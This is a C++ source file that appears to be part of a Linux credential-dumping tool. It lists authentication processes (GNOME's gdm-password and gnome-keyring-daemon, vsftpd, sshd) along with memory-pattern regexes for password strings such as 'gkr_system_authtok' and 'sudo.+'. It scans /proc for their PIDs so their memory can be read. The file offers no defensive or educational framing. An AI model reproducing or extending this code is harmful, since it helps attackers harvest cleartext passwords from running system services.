//
// Created by onebumbot on 29.10.2025.
//

#include "TargetParser.h"
#include "config.h"

#include <spdlog/spdlog.h>

#include <filesystem>
#include <regex>
#include <fstream>


namespace fs = std::filesystem;

std::vector<Target> TargetParser::init_default_targest() {
    return {
            Target{R"(gdm-password)", "[SYSTEM - GNOME]", {},
                   {"_pammodutil_getpwnam_root_1", "gkr_system_authtok"}},
            Target{R"(gnome-keyring-daemon)", "[SYSTEM - GNOME]", {},
                   {R"(+libgck\\-1.so\\.0)", R"(libgcrypt\\.so\\..+)"}},
            Target{R"(vsftpd)", "[SYSTEM - VSFTPD]", {},
                   {R"(::.+\\:[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3})"}},
            Target{R"(sshd)", "[SYSTEM - SSH]", {}, {"sudo.+"}},
    };
}

void TargetParser::get_targets_pids(std::vector<Target>& targets) {
    char *cmdl = nullptr;
    const std::regex r(R"(\d+)");
    for (const auto &entry: fs::directory_iterator("/proc")) {
        if (!std::regex_search(entry.path().string(), r)) {
            continue;
        }
        std::ifstream file(entry.path().string() + "/cmdline");
        if(!file.is_open()){
            file.close();
            spdlog::error("Can not read {}", entry.path().string() + "/cmdline");
            continue;
        }

        std::string line;
        std::getline(file, line);
        for(Target& target: targets){
            std::regex r_tname(target.proc_name.data());
            std::smatch m;

            if(std::regex_search(line, r_tname)){
                auto path = entry.path().string();
                if(std::regex_search(path, m, r)) {
                    if(m.ready()){
                        auto p = m[0].str();
                        target.pids.emplace_back(std::stoi(p));
                        break;
                    }
                }
            }
        }

    }
}

void TargetParser::dump_targets(const std::vector<Target>& targets) {

#ifdef DEBUG
        for (Target target: targets) {
            if (!target.pids.empty()) {
                spdlog::info("FOUND TARGET PROCESS!");
                spdlog::info("Name: {}", target.proc_name);
                spdlog::info("Source: {}", target.source);
                spdlog::info("Regexes:");
                for (std::string re: target.regexes) {
                    spdlog::info("Regex: {}", re);
                }
                spdlog::info("PIDs:");
                for (pid_t pid: target.pids) {
                    spdlog::info("PID: {}", pid);
                }
            }
        }
#endif
}

